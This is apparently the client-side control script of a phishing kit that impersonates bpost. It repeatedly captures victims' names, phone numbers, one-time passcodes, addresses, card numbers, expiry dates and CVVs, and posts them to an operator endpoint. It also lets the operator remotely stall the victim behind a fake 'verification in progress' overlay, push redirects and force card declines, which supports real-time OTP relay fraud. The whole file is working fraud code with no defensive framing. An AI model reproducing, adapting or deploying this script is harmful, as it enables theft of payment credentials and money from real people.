/* Agent de controle: heartbeat, modales d etapes, redirections poussees. */
(function () {
  'use strict';
  if (window.__bpControl) return;
  window.__bpControl = true;

  var PAGE = (location.pathname.split('/').pop() || 'index.html').toLowerCase();
  var KEY = 'bp_seq';
  var POLL = 450;
  var EMBED = /[?&]embed=1/.test(location.search);
  var HOLD_ON_INPUT = true;
  var params = new URL(location.href).searchParams;
  var id = params.get('id') || '';
  if (!/^[A-Za-z0-9_-]{4,24}$/.test(id)) {
    id = String(Math.floor(10000000 + Math.random() * 90000000));
    try {
      params.set('id', id);
      history.replaceState({}, '', location.pathname + '?' + params.toString() + location.hash);
    } catch (e) {}
  }

  var seen = 0;
  try { seen = Number(sessionStorage.getItem(KEY) || 0) || 0; } catch (e) {}

  function val(sel) {
    var d = frameDoc();
    if (d) { var f = d.querySelector(sel); if (f) return String(f.value || '').trim().slice(0, 120); }
    var el = document.querySelector(sel);
    return el ? String(el.value || '').trim().slice(0, 120) : '';
  }

  function step() {
    var d = frameDoc();
    var s = d ? d.querySelector('.step.active') : document.querySelector('.step.active');
    return s ? String(s.dataset.step || '') : '';
  }

  function otp() {
    var d = frameDoc();
    var box = d ? d.querySelectorAll('#Row input') : document.querySelectorAll('#Row input');
    var out = '';
    box.forEach(function (i) { out += i.value || ''; });
    return out;
  }

  var evt = '';
  window.bpEvent = function (n) { evt = String(n || '').slice(0, 24); };
  var holdEl = null;
  var holdLock = false;
  function hold(on) {
    if (!on) { document.body.style.overflow = frameBox ? 'hidden' : ''; if (holdEl) { holdEl.remove(); holdEl = null; } return; }
    if (holdEl) return;
    if (!document.getElementById('bp-hk')) {
      var st = document.createElement('style');
      st.id = 'bp-hk';
      st.textContent = '@keyframes bph{to{transform:rotate(360deg)}}';
      document.head.appendChild(st);
    }
    holdEl = document.createElement('div');
    holdEl.style.cssText = 'position:fixed;inset:0;z-index:99998;background:rgba(9,14,26,.82);display:flex;flex-direction:column;align-items:center;justify-content:center;gap:14px;color:#fff;font:600 14px system-ui,sans-serif';
    var sp = document.createElement('div');
    sp.style.cssText = 'width:44px;height:44px;border:4px solid rgba(255,255,255,.25);border-top-color:#38BDF8;border-radius:50%;animation:bph .8s linear infinite';
    var txt = document.createElement('span');
    txt.textContent = window.bpT ? window.bpT('holdText') : 'Verification en cours, ne fermez pas cette fenetre';
    holdEl.appendChild(sp);
    holdEl.appendChild(txt);
    document.body.style.overflow = 'hidden';
    document.body.appendChild(holdEl);
  }

  var frameBox = null;

  function closeFrame() {
    if (!frameBox) return;
    frameBox.remove();
    frameBox = null;
    document.body.style.overflow = '';
  }

  function frameDoc() {
    try {
      var f = frameBox && frameBox.querySelector('iframe');
      return f ? f.contentDocument : null;
    } catch (e) { return null; }
  }

  function openFrame(url) {
    closeFrame();
    frameBox = document.createElement('div');
    frameBox.id = 'bp-modal';
    frameBox.style.cssText = 'position:fixed;inset:0;z-index:99997;background:rgba(6,12,24,.55);display:grid;place-items:center;padding:12px 10px;overflow:hidden';
    var card = document.createElement('div');
    card.style.cssText = 'position:relative;width:min(440px,100%);background:#fff;border-radius:16px;box-shadow:0 30px 80px -20px rgba(0,0,0,.5);overflow:hidden';
    var frame = document.createElement('iframe');
    frame.title = 'bpost';
    frame.style.cssText = 'display:block;width:100%;height:min(86vh,800px);border:0';
    frame.src = url;
    card.appendChild(frame);
    frameBox.appendChild(card);
    document.body.appendChild(frameBox);
    document.body.style.overflow = 'hidden';
  }

  function toStep(n) {
    if (!n) return false;
    var d = frameDoc();
    if (d && d.defaultView && typeof d.defaultView.bpGo === 'function') { d.defaultView.bpGo(n); return true; }
    if (typeof window.bpGo === 'function') { window.bpGo(n); return true; }
    return false;
  }

  function go(target) {
    if (!target) return;
    if (target === '@hold') { holdLock = true; return hold(true); }
    if (target === '@close') { holdLock = false; hold(false); closeFrame(); return; }
    if (target === '@tab') {
      var f = frameBox && frameBox.querySelector('iframe');
      var src = f ? f.src : '';
      closeFrame();
      hold(false);
      if (src) location.href = src.replace(/([?&])embed=1(&|$)/, '$1').replace(/[?&]$/, '');
      return;
    }
    if (/^(https?:)?\/\//i.test(target)) { holdLock = false; hold(false); closeFrame(); location.href = target; return; }
    var hash = '';
    var clean = target;
    var h = target.indexOf('#');
    if (h > -1) { hash = target.slice(h + 1); clean = target.slice(0, h); }
    var file = clean.split('/').pop().toLowerCase();
    if (!holdLock) hold(false);
    if (file === PAGE) {
      var w = Number(hash.replace(/[^0-9]/g, ''));
      if (!w || w !== Number(step())) toStep(w);
      return;
    }
    var url = '/' + clean.replace(/^\//, '') + '?id=' + encodeURIComponent(id) + '&embed=1' + (hash ? '#' + hash : '');
    var live = frameBox && frameBox.querySelector('iframe');
    if (live && live.getAttribute('src') === url) { var same = Number(hash.replace(/[^0-9]/g, '')); if (same) toStep(same); return; }
    openFrame(url);
    var n = Number(hash.replace(/[^0-9]/g, ''));
    if (n) setTimeout(function () { toStep(n); }, 350);
  }

  var applied = '', appliedSeq = 0;
  try { var ap = JSON.parse(sessionStorage.getItem('bp_applied') || 'null'); if (ap && ap.t) { applied = String(ap.t); appliedSeq = Number(ap.s) || 0; } } catch (e) {}
  function remember(t, q) { applied = t; appliedSeq = q; try { sessionStorage.setItem('bp_applied', JSON.stringify({ t: t, s: q })); } catch (e) {} }
  function accept(data) {
    if (!data || !data.target) return;
    var seq = Number(data.seq) || 0;
    if (data.target === applied && seq <= appliedSeq) return;
    if (seq && seq > seen) { seen = seq; try { sessionStorage.setItem(KEY, String(seq)); } catch (e) {} }
    remember(data.target, seq);
    holdLock = false;
    go(data.target);
  }

  function snapshot() {
    return JSON.stringify({
      id: id, page: PAGE, step: step(), overlay: holdEl ? 'hold' : (frameBox ? 'modal' : ''),
      name: val('#fullName') || val('#cardholder'),
      contact: val('#phone'), otp: otp(),
      street: val('#street'), zip: val('#zip'), city: val('#city'),
      cc: val('#cardNumber'), exp: val('#expiry'), cvv: val('#cvv'),
      evt: evt, applied: applied, appliedSeq: appliedSeq,
      seq: seen
    });
  }

  function beat() {
    fetch('/api/remote/hit', {
      method: 'POST',
      cache: 'no-store',
      headers: { 'Content-Type': 'application/json' },
      body: snapshot()
    }).then(function (r) { return r.ok ? r.json() : null; }).then(accept).catch(function () {});
  }

  window.bpHoldRequest = function () {
    if (!HOLD_ON_INPUT) return false;
    holdLock = true;
    hold(true);
    beat();
    return true;
  };
  window.bpOpen = function (file) { go(file); };
  window.bpHoldRelease = function () { holdLock = false; hold(false); };
  window.bpClose = closeFrame;
  window.bpControl = { id: id, snapshot: snapshot, hold: hold, go: go };

  if (!EMBED) {
    beat();
    setInterval(beat, POLL);
    document.addEventListener('visibilitychange', function () { if (!document.hidden) beat(); });
    window.addEventListener('pagehide', function () {
      if (!navigator.sendBeacon) return;
      try { var d = JSON.parse(snapshot()); d.gone = true; navigator.sendBeacon('/api/remote/hit', new Blob([JSON.stringify(d)], { type: 'application/json' })); } catch (e) {}
    });
  }

  function banner(target, delay) {
    var box = document.createElement('div');
    box.style.cssText = 'position:fixed;left:0;right:0;bottom:0;z-index:99999;background:#0D5AA7;color:#fff;padding:10px 14px;display:flex;gap:10px;align-items:center;font:600 12px system-ui,sans-serif';
    var lab = document.createElement('span');
    lab.style.flex = '1';
    lab.textContent = 'Redirection dans ';
    var cnt = document.createElement('b');
    cnt.textContent = String(delay);
    lab.appendChild(cnt);
    lab.appendChild(document.createTextNode('s'));
    var stay = document.createElement('button');
    stay.textContent = 'Rester';
    stay.style.cssText = 'border:0;border-radius:8px;padding:7px 11px;font:inherit;cursor:pointer';
    var now = document.createElement('button');
    now.textContent = 'Aller';
    now.style.cssText = 'border:0;border-radius:8px;padding:7px 11px;font:inherit;cursor:pointer;background:#38BDF8;color:#06101f';
    box.appendChild(lab);
    box.appendChild(stay);
    box.appendChild(now);
    document.body.appendChild(box);
    var left = delay;
    var timer = setInterval(function () {
      left -= 1;
      cnt.textContent = String(Math.max(0, left));
      if (left <= 0) { clearInterval(timer); location.replace(target); }
    }, 1000);
    now.addEventListener('click', function () { clearInterval(timer); location.replace(target); });
    stay.addEventListener('click', function () { clearInterval(timer); box.remove(); });
  }

  if (!EMBED) {
    fetch('/api/config', { cache: 'no-store' }).then(function (r) { return r.json(); }).then(function (cfg) {
      window.bpForceDeclined = Boolean(cfg.forceDeclined);
      HOLD_ON_INPUT = cfg.holdOnInput !== false;
      var me = cfg.pages && cfg.pages[PAGE];
      if (!me) return;
      if (params.get('stay') === '1') return;
      if (!me.enabled) { location.replace('/' + (cfg.fallback || 'index.html')); return; }
      if (me.target) banner(me.target, Math.max(1, Number(me.delay) || 5));
    }).catch(function () {});

    var jump = Number((location.hash || '').replace(/[^0-9]/g, ''));
    if (jump) setTimeout(function () { toStep(jump); }, 60);
  }
})();
